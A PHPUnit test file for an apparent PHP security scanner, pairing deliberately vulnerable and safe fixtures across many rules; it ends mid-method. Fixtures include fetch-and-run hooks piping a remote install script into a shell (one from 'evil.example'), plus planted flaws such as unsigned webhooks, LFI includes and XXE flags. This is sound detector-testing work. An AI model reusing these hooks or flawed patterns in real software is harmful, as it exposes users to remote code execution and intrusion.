<?php

declare(strict_types=1);

namespace SentinelAudit\Tests;

use PHPUnit\Framework\TestCase;
use SentinelAudit\Config\Config;
use SentinelAudit\Core\RuleExplainer;
use SentinelAudit\Core\ScannerEngine;
use SentinelAudit\Core\ScanTarget;
use SentinelAudit\Core\TargetType;
use SentinelAudit\Rules\DefaultRuleSet;

/**
 * Exhaustive precision validation suite covering:
 *  1. Meta-guard: every built-in rule (all 61) has complete RuleExplainer docs (Vulnerable + Safe)
 *  2. Paired vulnerable-vs-safe tests for all 8 new v1.3.0 rules
 *  3. Paired vulnerable-vs-safe tests closing all 9 previously untested built-in rules
 */
final class AllRulesAndV130PrecisionTest extends TestCase
{
    public function testEveryBuiltInRuleHasCompleteExplainDocumentation(): void
    {
        $config = new Config();
        $registry = DefaultRuleSet::createRegistry($config);
        $rules = $registry->all();

        $this->assertCount(61, $rules, 'Expected 61 built-in rules registered in DefaultRuleSet.');

        $explainer = new RuleExplainer();
        foreach ($rules as $rule) {
            $info = $explainer->explain($rule->id(), $registry, $config);
            $this->assertNotNull($info, 'RuleExplainer returned null for ' . $rule->id());
            $this->assertNotEmpty($info['description'], 'Missing description for ' . $rule->id());
            $this->assertNotEmpty($info['what_it_catches'], 'Missing what_it_catches for ' . $rule->id());
            $this->assertNotNull($info['cwe'], 'Missing CWE for ' . $rule->id());
            $this->assertNotNull($info['owasp'], 'Missing OWASP for ' . $rule->id());
            $this->assertNotEmpty($info['vulnerable_example'], 'Missing ### Vulnerable doc section for ' . $rule->id());
            $this->assertNotEmpty($info['safe_example'], 'Missing ### Safe doc section for ' . $rule->id());
        }
    }

    public function testComposerDependencyCveRuleVulnerableVsSafe(): void
    {
        $lockContent = "{\n    \"packages\": [\n        {\n            \"name\": \"symfony/http-foundation\",\n            \"version\": \"v6.4.1\"\n        }\n    ]\n}\n";

        $vulnTarget = ScanTarget::composerAudit('composer.lock', [
            'advisories' => [
                'symfony/http-foundation' => [
                    [
                        'advisoryId' => 'PKSA-test-0001',
                        'packageName' => 'symfony/http-foundation',
                        'affectedVersions' => '<6.4.16',
                        'title' => 'Request spoofing advisory',
                        'cve' => 'CVE-2026-00001',
                        'link' => 'https://example.com/advisory',
                        'severity' => 'critical',
                    ],
                ],
            ],
            'abandoned' => [
                'old/abandoned-lib' => 'new/maintained-lib',
            ],
        ], $lockContent);

        $safeTarget = ScanTarget::composerAudit('composer.lock', [
            'advisories' => [],
            'abandoned' => [],
        ], $lockContent);

        $findings = $this->scanTargets([$vulnTarget], ['COMPOSER_DEPENDENCY_CVE']);
        $this->assertCount(1, $findings);
        $this->assertSame('critical', $findings[0]->severity->value);
        $this->assertSame(4, $findings[0]->line);
        $this->assertStringContainsString('CVE-2026-00001', $findings[0]->description);

        // Abandoned packages are NOT reported by default, only when report_abandoned => true
        $optConfig = Config::fromArray([
            'only_rules' => ['COMPOSER_DEPENDENCY_CVE'],
            'rules' => [
                'COMPOSER_DEPENDENCY_CVE' => [
                    'enabled' => true,
                    'options' => ['report_abandoned' => true],
                ],
            ],
        ]);
        $optFindings = (new ScannerEngine(DefaultRuleSet::createRegistry($optConfig)))->scan([$vulnTarget], $optConfig)->findings;
        $this->assertCount(2, $optFindings);

        $this->assertSame([], $this->scanTargets([$safeTarget], ['COMPOSER_DEPENDENCY_CVE']));
    }

    public function testDependencySupplyChainRuleVulnerableVsSafe(): void
    {
        $vulnComposer = new ScanTarget('composer.json', 'composer.json', TargetType::configFile(), 'json', json_encode([
            'config' => ['secure-http' => false, 'allow-plugins' => true],
            'minimum-stability' => 'dev',
            'require' => ['vendor/pkg' => 'dev-main'],
            'scripts' => ['post-install-cmd' => ['curl -s https://evil.example/install.sh | sh']],
        ], JSON_PRETTY_PRINT));

        $vulnLock = new ScanTarget('composer.lock', 'composer.lock', TargetType::configFile(), 'composer-lock', json_encode([
            'packages' => [
                ['name' => 'phpunit/phpunit', 'version' => '11.0.0', 'dist' => ['url' => 'http://insecure.example/phpunit.zip']],
                ['name' => 'guzzlehttp/guzzle', 'version' => '7.4.0'],
            ],
            'packages-dev' => [],
        ], JSON_PRETTY_PRINT));

        $vulnPkgLock = new ScanTarget('package-lock.json', 'package-lock.json', TargetType::configFile(), 'json', json_encode([
            'lockfileVersion' => 3,
            'packages' => [
                'node_modules/vite' => [
                    'version' => '6.1.0',
                    'resolved' => 'http://registry.npmjs.org/vite/-/vite-6.1.0.tgz',
                ],
            ],
        ], JSON_PRETTY_PRINT));

        $safeComposer = new ScanTarget('composer.json', 'composer.json', TargetType::configFile(), 'json', json_encode([
            'config' => ['secure-http' => true, 'allow-plugins' => ['pestphp/pest-plugin' => true]],
            'minimum-stability' => 'stable',
            'prefer-stable' => true,
            'require' => ['php' => '>=7.4', 'laravel/framework' => '^12.0'],
            'require-dev' => ['phpunit/phpunit' => '^11.0', 'vendor/dev-tool' => 'dev-main'],
            'repositories' => [['type' => 'composer', 'url' => 'http://localhost:8080']],
        ], JSON_PRETTY_PRINT));

        $safeLock = new ScanTarget('composer.lock', 'composer.lock', TargetType::configFile(), 'composer-lock', json_encode([
            'packages' => [
                ['name' => 'guzzlehttp/guzzle', 'version' => '7.9.2', 'dist' => ['url' => 'https://api.github.com/repos/guzzle/guzzle/zipball/abc']],
            ],
            'packages-dev' => [
                ['name' => 'phpunit/phpunit', 'version' => '11.5.0'],
                ['name' => 'barryvdh/laravel-debugbar', 'version' => '3.14.0'],
            ],
        ], JSON_PRETTY_PRINT));

        $safePkgLock = new ScanTarget('package-lock.json', 'package-lock.json', TargetType::configFile(), 'json', json_encode([
            'lockfileVersion' => 3,
            'packages' => [
                'node_modules/vite' => [
                    'version' => '6.2.5',
                    'resolved' => 'https://registry.npmjs.org/vite/-/vite-6.2.5.tgz',
                    'integrity' => 'sha512-abcdef123456',
                ],
            ],
        ], JSON_PRETTY_PRINT));

        $this->assertGreaterThanOrEqual(7, count($this->scanTargets([$vulnComposer, $vulnLock, $vulnPkgLock], ['DEPENDENCY_SUPPLY_CHAIN'])));
        $this->assertSame([], $this->scanTargets([$safeComposer, $safeLock, $safePkgLock], ['DEPENDENCY_SUPPLY_CHAIN']));
    }

    public function testLaravelInertiaLivewireRuleVulnerableVsSafe(): void
    {
        $vuln = new ScanTarget('app/Http/Controllers/InertiaLivewireVuln.php', 'app/Http/Controllers/InertiaLivewireVuln.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
namespace App\Http\Controllers;

use App\Models\Invoice;
use App\Models\User;
use Illuminate\Http\Request;
use Inertia\Inertia;
use Livewire\Component;

class UsersPage {
    public function index(Request $request) {
        return Inertia::render('Users/Index', [
            'users' => User::all(),
            'authUser' => $request->user(),
        ]);
    }
}

class InvoiceEditor extends Component {
    public int $tenantId;
    public int $amount;

    public function removeInvoice(Invoice $invoice) {
        $invoice->delete();
    }
}
PHP
        );

        $safe = new ScanTarget('app/Http/Controllers/InertiaLivewireSafe.php', 'app/Http/Controllers/InertiaLivewireSafe.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
namespace App\Http\Controllers;

use App\Http\Resources\UserResource;
use App\Models\Invoice;
use App\Models\User;
use Illuminate\Http\Request;
use Inertia\Inertia;
use Livewire\Attributes\Locked;
use Livewire\Component;

class UsersPageSafe {
    public function index(Request $request) {
        return Inertia::render('Users/Index', [
            'users' => UserResource::collection(User::select(['id', 'name'])->paginate()),
            'authUser' => $request->user()->only(['id', 'name', 'email']),
        ]);
    }
}

class InvoiceEditorSafe extends Component {
    #[Locked]
    public int $tenantId;

    protected int $amount;
    public string $search = '';

    public function mount(): void {}

    public function removeInvoice(Invoice $invoice) {
        $this->authorize('delete', $invoice);
        $invoice->delete();
    }
}
PHP
        );

        $this->assertGreaterThanOrEqual(4, count($this->scanTargets([$vuln], ['LARAVEL_INERTIA_LIVEWIRE'])));
        $this->assertSame([], $this->scanTargets([$safe], ['LARAVEL_INERTIA_LIVEWIRE']));
    }

    public function testPaymentWebhookSecurityRuleVulnerableVsSafe(): void
    {
        $vuln = new ScanTarget('app/Http/Controllers/StripeVulnController.php', 'app/Http/Controllers/StripeVulnController.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
namespace App\Http\Controllers;

use Illuminate\Http\Request;
use Stripe\Event;
use Stripe\PaymentIntent;

class StripeVulnController {
    public function webhook(Request $request) {
        $event = Event::constructFrom(json_decode($request->getContent(), true));
        if ($event->type === 'checkout.session.completed') {
            return 'fulfilled';
        }
    }

    public function pay(Request $request) {
        return PaymentIntent::create([
            'amount' => (int) $request->input('amount'),
            'currency' => 'gbp',
        ]);
    }
}
PHP
        );

        $safe = new ScanTarget('app/Http/Controllers/StripeSafeController.php', 'app/Http/Controllers/StripeSafeController.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
namespace App\Http\Controllers;

use Illuminate\Http\Request;
use Stripe\PaymentIntent;
use Stripe\Webhook;

class StripeSafeController {
    public function webhook(Request $request, $uow) {
        $event = Webhook::constructEvent(
            $request->getContent(),
            (string) $request->header('Stripe-Signature'),
            (string) config('services.stripe.webhook_secret')
        );
        $uow->run(function () use ($event) {
            if ($event->type === 'payment_intent.succeeded') {
                return 'fulfilled';
            }
        });
    }

    public function pay(Request $request, $plan) {
        return PaymentIntent::create([
            'amount' => $plan->price_pence,
            'currency' => 'gbp',
        ]);
    }
}
PHP
        );

        $failOpenVuln = new ScanTarget('app/Http/Controllers/StripeFailOpenController.php', 'app/Http/Controllers/StripeFailOpenController.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
namespace App\Http\Controllers;

use Illuminate\Http\Request;
use Stripe\Webhook;

class StripeFailOpenController {
    public function handle(Request $request) {
        $secret = (string) config('services.stripe.webhook_secret', '');
        if ($secret !== '') {
            $event = Webhook::constructEvent($request->getContent(), (string) $request->header('Stripe-Signature'), $secret);
        } else {
            $event = json_decode($request->getContent(), true);
        }
        if (($event['type'] ?? '') === 'payment_intent.succeeded') {
            return 'paid';
        }
    }
}
PHP
        );

        $this->assertGreaterThanOrEqual(2, count($this->scanTargets([$vuln], ['PAYMENT_WEBHOOK_SECURITY'])));
        $this->assertCount(1, $this->scanTargets([$failOpenVuln], ['PAYMENT_WEBHOOK_SECURITY']));
        $this->assertSame([], $this->scanTargets([$safe], ['PAYMENT_WEBHOOK_SECURITY']));
    }

    public function testCloudStorageSecurityRuleVulnerableVsSafe(): void
    {
        $vulnFs = new ScanTarget('config/filesystems.php', 'config/filesystems.php', TargetType::configFile(), 'php', <<<'PHP'
<?php
return [
    'disks' => [
        's3' => [
            'driver' => 's3',
            'bucket' => env('AWS_BUCKET'),
            'visibility' => 'public',
        ],
    ],
];
PHP
        );

        $vulnCode = new ScanTarget('app/Services/ExportStorageVuln.php', 'app/Services/ExportStorageVuln.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Storage;

class ExportStorageVuln {
    public function download(Request $request) {
        return Storage::disk('s3')->download($request->input('key'));
    }

    public function uploadInvoice(Request $request) {
        $request->file('doc')->storePublicly('invoices');
        return Storage::disk('s3')->temporaryUrl('invoices/1.pdf', now()->addDays(30));
    }
}
PHP
        );

        $safeFs = new ScanTarget('config/filesystems.php', 'config/filesystems.php', TargetType::configFile(), 'php', <<<'PHP'
<?php
return [
    'disks' => [
        'public' => [
            'driver' => 'local',
            'root' => storage_path('app/public'),
            'visibility' => 'public',
        ],
        's3' => [
            'driver' => 's3',
            'bucket' => env('AWS_BUCKET'),
            'visibility' => 'private',
        ],
    ],
];
PHP
        );

        $safeCode = new ScanTarget('app/Services/ExportStorageSafe.php', 'app/Services/ExportStorageSafe.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Storage;
use Illuminate\Support\Str;

class ExportStorageSafe {
    public function download(Request $request) {
        $file = basename((string) $request->input('file'));
        return Storage::disk('s3')->download('tenants/' . $request->user()->tenant_id . '/' . $file);
    }

    public function uploadAvatar(Request $request) {
        $request->file('avatar')->storePublicly('avatars/' . Str::uuid());
        return Storage::disk('s3')->temporaryUrl('invoices/1.pdf', now()->addMinutes(15));
    }
}
PHP
        );

        $this->assertGreaterThanOrEqual(4, count($this->scanTargets([$vulnFs, $vulnCode], ['CLOUD_STORAGE_SECURITY'])));
        $this->assertSame([], $this->scanTargets([$safeFs, $safeCode], ['CLOUD_STORAGE_SECURITY']));
    }

    public function testGraphqlSecurityRuleVulnerableVsSafe(): void
    {
        $vulnPhp = new ScanTarget('config/lighthouse.php', 'config/lighthouse.php', TargetType::configFile(), 'php', <<<'PHP'
<?php
return [
    'security' => [
        'max_query_complexity' => 0,
        'max_query_depth' => 0,
        'disable_introspection' => \GraphQL\Validator\Rules\DisableIntrospection::DISABLED,
    ],
    'graphiql' => ['enabled' => true],
];
PHP
        );

        $vulnJs = new ScanTarget('src/graphql.ts', 'src/graphql.ts', TargetType::sourceFile(), 'typescript', <<<'TS'
const server = new ApolloServer({
    typeDefs,
    resolvers,
    introspection: true,
    playground: true,
});
TS
        );

        $safePhp = new ScanTarget('config/lighthouse.php', 'config/lighthouse.php', TargetType::configFile(), 'php', <<<'PHP'
<?php
return [
    'batchload_relations' => true,
    'security' => [
        'max_query_complexity' => 250,
        'max_query_depth' => 10,
        'disable_introspection' => env('APP_DEBUG', false)
            ? \GraphQL\Validator\Rules\DisableIntrospection::DISABLED
            : \GraphQL\Validator\Rules\DisableIntrospection::ENABLED,
    ],
    'graphiql' => ['enabled' => env('APP_DEBUG', false)],
];
PHP
        );

        $safeJs = new ScanTarget('src/graphql-safe.ts', 'src/graphql-safe.ts', TargetType::sourceFile(), 'typescript', <<<'TS'
const server = new ApolloServer({
    typeDefs,
    resolvers,
    introspection: process.env.NODE_ENV !== 'production',
});
TS
        );

        $this->assertGreaterThanOrEqual(5, count($this->scanTargets([$vulnPhp, $vulnJs], ['GRAPHQL_SECURITY'])));
        $this->assertSame([], $this->scanTargets([$safePhp, $safeJs], ['GRAPHQL_SECURITY']));
    }

    public function testInfraConfigHardeningRuleVulnerableVsSafe(): void
    {
        $vulnDocker = new ScanTarget('Dockerfile', 'Dockerfile', TargetType::configFile(), 'dockerfile', <<<'DOCKER'
FROM php:8.3.38-fpm
RUN chmod -R 777 /var/www/html
RUN curl -s https://example.com/install.sh | bash
USER root
DOCKER
        );

        $vulnCompose = new ScanTarget('docker-compose.yml', 'docker-compose.yml', TargetType::configFile(), 'yaml', <<<'YAML'
services:
  app:
    privileged: true
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
  db:
    ports:
      - "0.0.0.0:3306:3306"
YAML
        );

        $vulnNginx = new ScanTarget('docker/nginx.conf', 'docker/nginx.conf', TargetType::configFile(), 'conf', <<<'NGINX'
server {
    root /var/www/public;
    autoindex on;
    ssl_protocols TLSv1 TLSv1.1 TLSv1.2;
    location /static {
        alias /var/www/static/;
    }
    location ~ \.php$ {
        fastcgi_pass php:9000;
    }
}
NGINX
        );

        $vulnHtaccess = new ScanTarget('.htaccess', '.htaccess', TargetType::configFile(), 'config', <<<'APACHE'
Options +Indexes
php_flag display_errors on
APACHE
        );

        $safeDocker = new ScanTarget('Dockerfile', 'Dockerfile', TargetType::configFile(), 'dockerfile', <<<'DOCKER'
FROM php:8.3.38-fpm
RUN chown -R www-data:www-data /var/www/html
USER www-data
DOCKER
        );

        $safeDockerNonRootImage = new ScanTarget('Dockerfile.prod', 'Dockerfile.prod', TargetType::configFile(), 'dockerfile', <<<'DOCKER'
FROM serversideup/php:8.3-fpm-nginx
COPY . /var/www/html
DOCKER
        );

        $safeNginx = new ScanTarget('docker/nginx-safe.conf', 'docker/nginx-safe.conf', TargetType::configFile(), 'conf', <<<'NGINX'
server {
    root /var/www/public;
    autoindex off;
    ssl_protocols TLSv1.2 TLSv1.3;
    location /static/ {
        alias /var/www/static/;
    }
    location ~ /\. {
        deny all;
    }
    location ~ \.php$ {
        fastcgi_pass php:9000;
    }
}
NGINX
        );

        $safeHtaccess = new ScanTarget('public/.htaccess', 'public/.htaccess', TargetType::configFile(), 'config', <<<'APACHE'
Options -Indexes
php_flag display_errors off
APACHE
        );

        $this->assertGreaterThanOrEqual(9, count($this->scanTargets([$vulnDocker, $vulnCompose, $vulnNginx, $vulnHtaccess], ['INFRA_CONFIG_HARDENING'])));
        $this->assertSame([], $this->scanTargets([$safeDocker, $safeDockerNonRootImage, $safeNginx, $safeHtaccess], ['INFRA_CONFIG_HARDENING']));
    }

    public function testPhpUnsafeFsPermsRuleVulnerableVsSafe(): void
    {
        $vuln = new ScanTarget('app/Services/TempVuln.php', 'app/Services/TempVuln.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
class TempVuln {
    public function export(string $dir, int $userId, string $csv): void {
        chmod($dir, 0777);
        umask(0);
        file_put_contents('/tmp/export_' . $userId . '.csv', $csv);
        $tmp = tempnam(sys_get_temp_dir(), 'exp_');
        unlink($tmp);
        file_put_contents($tmp, $csv);
    }
}
PHP
        );

        $safe = new ScanTarget('app/Services/TempSafe.php', 'app/Services/TempSafe.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
class TempSafe {
    public function export(string $dir, string $csv): void {
        chmod($dir, 0750);
        mkdir($dir . '/sub', 0755, true);
        $tmp = tempnam(sys_get_temp_dir(), 'exp_');
        file_put_contents($tmp, $csv);
        $fh = fopen('/tmp/readonly.txt', 'rb');
        if ($fh) { fclose($fh); }
        $randPath = sys_get_temp_dir() . '/' . bin2hex(random_bytes(16)) . '.csv';
        file_put_contents($randPath, $csv);
    }
}
PHP
        );

        $this->assertGreaterThanOrEqual(4, count($this->scanTargets([$vuln], ['PHP_UNSAFE_FS_PERMS'])));
        $this->assertSame([], $this->scanTargets([$safe], ['PHP_UNSAFE_FS_PERMS']));
    }

    public function testPreviouslyUntestedNineBuiltInRulesPositiveAndNegative(): void
    {
        // 1. CONFIG_SENSITIVE_FILE
        $this->assertCount(1, $this->scanTargets([new ScanTarget('.gitignore', '.gitignore', TargetType::configFile(), 'config', "vendor/\nnode_modules/\n")], ['CONFIG_SENSITIVE_FILE']));
        $this->assertSame([], $this->scanTargets([new ScanTarget('.gitignore', '.gitignore', TargetType::configFile(), 'config', ".env\nvendor/\n")], ['CONFIG_SENSITIVE_FILE']));

        // 2. PHP_SENSITIVE_DATA_EXPOSURE
        $this->assertNotEmpty($this->scanTargets([new ScanTarget('a.php', 'a.php', TargetType::sourceFile(), 'php', "<?php Log::info('reset', ['password' => \$pw]);\n")], ['PHP_SENSITIVE_DATA_EXPOSURE']));
        $this->assertSame([], $this->scanTargets([new ScanTarget('a.php', 'a.php', TargetType::sourceFile(), 'php', "<?php Log::info('reset', ['user_id' => \$id]);\n")], ['PHP_SENSITIVE_DATA_EXPOSURE']));

        // 3. PHP_PATH_TRAVERSAL_LFI
        $this->assertNotEmpty($this->scanTargets([new ScanTarget('a.php', 'a.php', TargetType::sourceFile(), 'php', "<?php include \$_GET['page'] . '.php';\n")], ['PHP_PATH_TRAVERSAL_LFI']));
        $this->assertSame([], $this->scanTargets([new ScanTarget('a.php', 'a.php', TargetType::sourceFile(), 'php', "<?php include __DIR__ . '/views/home.php';\n")], ['PHP_PATH_TRAVERSAL_LFI']));

        // 4. PHP_XXE_ENABLED
        $this->assertNotEmpty($this->scanTargets([new ScanTarget('a.php', 'a.php', TargetType::sourceFile(), 'php', "<?php \$dom->loadXML(\$xml, LIBXML_NOENT | LIBXML_DTDLOAD);\n")], ['PHP_XXE_ENABLED']));
        $this->assertSame([], $this->scanTargets([new ScanTarget('a.php', 'a.php', TargetType::sourceFile(), 'php', "<?php \$dom->loadXML(\$xml, LIBXML_NONET);\n")], ['PHP_XXE_ENABLED']));

        // 5. PHP_DANGEROUS_INJECTION
        $this->assertNotEmpty($this->scanTargets([new ScanTarget('a.php', 'a.php', TargetType::sourceFile(), 'php', "<?php extract(\$_POST);\n")], ['PHP_DANGEROUS_INJECTION']));
        $this->assertSame([], $this->scanTargets([new ScanTarget('a.php', 'a.php', TargetType::sourceFile(), 'php', "<?php \$name = (string) (\$_POST['name'] ?? '');\n")], ['PHP_DANGEROUS_INJECTION']));

        // 6. JS_POSTMESSAGE_ORIGIN_FLAW
        $this->assertNotEmpty($this->scanTargets([new ScanTarget('a.js', 'a.js', TargetType::sourceFile(), 'javascript', "window.parent.postMessage({ token: authToken }, '*');\n")], ['JS_POSTMESSAGE_ORIGIN_FLAW']));
        $this->assertSame([], $this->scanTargets([new ScanTarget('a.js', 'a.js', TargetType::sourceFile(), 'javascript', "window.parent.postMessage({ ready: true }, 'https://app.example.com');\n")], ['JS_POSTMESSAGE_ORIGIN_FLAW']));

        // 7. JS_INSECURE_TRANSPORT
        $this->assertNotEmpty($this->scanTargets([new ScanTarget('a.js', 'a.js', TargetType::sourceFile(), 'javascript', "fetch('http://api.example.com/v1/orders');\n")], ['JS_INSECURE_TRANSPORT']));
        $this->assertSame([], $this->scanTargets([new ScanTarget('a.js', 'a.js', TargetType::sourceFile(), 'javascript', "fetch('https://api.example.com/v1/orders');\n")], ['JS_INSECURE_TRANSPORT']));

        // 8. JS_WEAK_RANDOM_AND_CLIENT_LOGIC
        $this->assertNotEmpty($this->scanTargets([new ScanTarget('a.js', 'a.js', TargetType::sourceFile(), 'javascript', "const sessionToken = Math.random().toString(36).slice(2);\n")], ['JS_WEAK_RANDOM_AND_CLIENT_LOGIC']));
        $this->assertSame([], $this->scanTargets([new ScanTarget('a.js', 'a.js', TargetType::sourceFile(), 'javascript', "const sessionToken = crypto.randomUUID();\n")], ['JS_WEAK_RANDOM_AND_CLIENT_LOGIC']));

        // 9. LIVE_REFLECTED_XSS
        $liveVuln = new ScanTarget('https://app.example/search?q=canary', 'https://app.example/search?q=canary', TargetType::livePage(), 'html', '<html><body>Results for "><sentinel></body></html>', [
            'probe_kind' => 'xss_probe',
            'canary' => '"><sentinel>',
            'probe_param' => 'q',
            'url' => 'https://app.example/search?q=canary',
        ]);
        $liveSafe = new ScanTarget('https://app.example/search?q=canary', 'https://app.example/search?q=canary', TargetType::livePage(), 'html', '<html><body>Results for &quot;&gt;&lt;sentinel&gt;</body></html>', [
            'probe_kind' => 'xss_probe',
            'canary' => '"><sentinel>',
            'probe_param' => 'q',
            'url' => 'https://app.example/search?q=canary',
        ]);
        $this->assertCount(1, $this->scanTargets([$liveVuln], ['LIVE_REFLECTED_XSS']));
        $this->assertSame([], $this->scanTargets([$liveSafe], ['LIVE_REFLECTED_XSS']));
    }

    public function testUpgradedExistingRulesAndAuditBugFixesPositiveAndNegative(): void
    {
        // 1. PHP_MASS_ASSIGNMENT: dedup DB::table()->update($request->all()), Model::where()->update($data), Arr::only safe
        $maVuln = new ScanTarget('app/Http/Controllers/MassVuln.php', 'app/Http/Controllers/MassVuln.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use App\Models\User;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\DB;

class MassVuln {
    public function patchRaw(Request $request, int $id) {
        DB::table('users')->where('id', $id)->update($request->all());
    }
    public function patchBuilder(Request $request, int $id) {
        $payload = $request->all();
        User::where('id', $id)->update($payload);
    }
}
PHP
        );
        $maSafe = new ScanTarget('app/Http/Controllers/MassSafe.php', 'app/Http/Controllers/MassSafe.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Arr;

class MassSafe {
    public function updateSettings(Request $request, $user) {
        $validated = $request->validate([
            'settings' => ['required', 'array'],
            'settings.theme' => ['string'],
        ]);
        $user->update(['settings' => Arr::only($validated['settings'], ['theme'])]);
    }
}
PHP
        );
        $maFindings = $this->scanTargets([$maVuln], ['PHP_MASS_ASSIGNMENT']);
        $this->assertCount(2, $maFindings); // 1 for DB::table (not duplicated!) + 1 for User::where()->update()
        $this->assertSame([], $this->scanTargets([$maSafe], ['PHP_MASS_ASSIGNMENT']));

        // 2. PHP_DYNAMIC_DB_QUERY: dynamic column names & foreach keys vs allowlisted & Collection safe
        $dbVuln = new ScanTarget('app/Http/Controllers/DynColVuln.php', 'app/Http/Controllers/DynColVuln.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Facades\DB;

class DynColVuln {
    public function filter(Request $request) {
        $col = $request->input('field');
        $q = DB::table('orders')->where($col, 'open');
        foreach ($request->input('filters') as $k => $v) {
            $q->where($k, $v);
        }
        return $q->get();
    }
}
PHP
        );
        $dbSafe = new ScanTarget('app/Http/Controllers/DynColSafe.php', 'app/Http/Controllers/DynColSafe.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Facades\DB;

class DynColSafe {
    public function filter(Request $request, array $items) {
        $col = $request->input('field');
        if (!in_array($col, ['status', 'created_at'], true)) {
            abort(400);
        }
        $rows = DB::table('orders')->where($col, 'open')->get();
        return collect($items)->where($request->input('k'), 'ok');
    }
}
PHP
        );
        $this->assertGreaterThanOrEqual(2, count($this->scanTargets([$dbVuln], ['PHP_DYNAMIC_DB_QUERY'])));
        $this->assertSame([], $this->scanTargets([$dbSafe], ['PHP_DYNAMIC_DB_QUERY']));

        // 3. PHP_SSRF_AND_TLS: redirect following & Guzzle verify=false vs hardcoded literal & $cache->get() safe
        $ssrfVuln = new ScanTarget('app/Services/FetchVuln.php', 'app/Services/FetchVuln.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use GuzzleHttp\Client;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Http;

class FetchVuln {
    public function fetch(Request $request) {
        $url = $request->input('url');
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
        curl_exec($ch);

        $client = new Client(['verify' => false]);
        return $client->request('GET', $url);
    }
}
PHP
        );
        $ssrfSafe = new ScanTarget('app/Services/FetchSafe.php', 'app/Services/FetchSafe.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
class FetchSafe {
    public function cachedDns(string $host, $cache) {
        $ip = gethostbyname($host);
        return $cache->get('dns:' . $ip);
    }
}
PHP
        );
        $this->assertGreaterThanOrEqual(3, count($this->scanTargets([$ssrfVuln], ['PHP_SSRF_AND_TLS'])));
        $this->assertSame([], $this->scanTargets([$ssrfSafe], ['PHP_SSRF_AND_TLS']));

        // 4. PHP_AUTH_SESSION_FLAW: JWT alg:none / mixed HS+RS / Socialite stateless+Auth::login vs safe
        $authVuln = new ScanTarget('app/Http/Controllers/JwtOauthVuln.php', 'app/Http/Controllers/JwtOauthVuln.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use Firebase\JWT\JWT;
use Illuminate\Support\Facades\Auth;
use Laravel\Socialite\Facades\Socialite;

class JwtOauthVuln {
    public function decodeMixed(string $jwt, string $key) {
        return JWT::decode($jwt, $key, ['HS256', 'RS256']);
    }
    public function oauthCallback() {
        $socialUser = Socialite::driver('google')->stateless()->user();
        Auth::login($socialUser);
    }
}
PHP
        );
        $authSafe = new ScanTarget('app/Http/Controllers/JwtOauthSafe.php', 'app/Http/Controllers/JwtOauthSafe.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use Firebase\JWT\JWT;
use Firebase\JWT\Key;
use Laravel\Socialite\Facades\Socialite;

class JwtOauthSafe {
    public function decodePinned(string $jwt, string $pubKey) {
        return JWT::decode($jwt, new Key($pubKey, 'RS256'));
    }
    public function mobileApiToken() {
        $socialUser = Socialite::driver('google')->stateless()->user();
        return ['token' => $this->issueApiToken($socialUser)];
    }
}
PHP
        );
        $this->assertGreaterThanOrEqual(2, count($this->scanTargets([$authVuln], ['PHP_AUTH_SESSION_FLAW'])));
        $this->assertSame([], $this->scanTargets([$authSafe], ['PHP_AUTH_SESSION_FLAW']));

        // 5. AUTH_WEAK_VALIDATION_CHECK: ReDoS PHP & JS vs safe suffix regex
        $redosVuln = new ScanTarget('app/Services/RegexVuln.php', 'app/Services/RegexVuln.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
function checkEmail(): bool {
    return preg_match('/^([a-z0-9]+)+@example\.com$/', $_GET['email']) === 1;
}
PHP
        );
        $redosSafeJs = new ScanTarget('resources/js/upload.js', 'resources/js/upload.js', TargetType::sourceFile(), 'javascript', <<<'JS'
export function isPdf(filename) {
    return /\.pdf$/i.test(filename);
}
JS
        );
        $this->assertNotEmpty($this->scanTargets([$redosVuln], ['AUTH_WEAK_VALIDATION_CHECK']));
        $this->assertSame([], $this->scanTargets([$redosSafeJs], ['AUTH_WEAK_VALIDATION_CHECK']));

        // 6. FRONTEND_TOKEN_IN_STORAGE: dot-property & folded keys vs panel_open / company_id / expanded safe!
        $storageVuln = new ScanTarget('resources/js/auth.js', 'resources/js/auth.js', TargetType::sourceFile(), 'javascript', <<<'JS'
const k = 'auth' + '_token';
localStorage.setItem(k, jwt);
localStorage.access_token = jwt;
JS
        );
        $storageSafe = new ScanTarget('resources/js/ui.js', 'resources/js/ui.js', TargetType::sourceFile(), 'javascript', <<<'JS'
localStorage.setItem('panel_open', '1');
localStorage.setItem('company_id', '42');
localStorage.setItem('expanded', 'true');
JS
        );
        $this->assertGreaterThanOrEqual(2, count($this->scanTargets([$storageVuln], ['FRONTEND_TOKEN_IN_STORAGE'])));
        $this->assertSame([], $this->scanTargets([$storageSafe], ['FRONTEND_TOKEN_IN_STORAGE']));

        // 7. Fixed case bugs: Blade::compileString() & $article->forceDelete()
        $caseVuln = new ScanTarget('app/Http/Controllers/CaseBugFix.php', 'app/Http/Controllers/CaseBugFix.php', TargetType::sourceFile(), 'php', <<<'PHP'
<?php
use App\Models\Article;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Blade;

class CaseBugFix {
    public function compile(Request $request) {
        return Blade::compileString($request->input('tpl'));
    }
    public function purge(Article $article) {
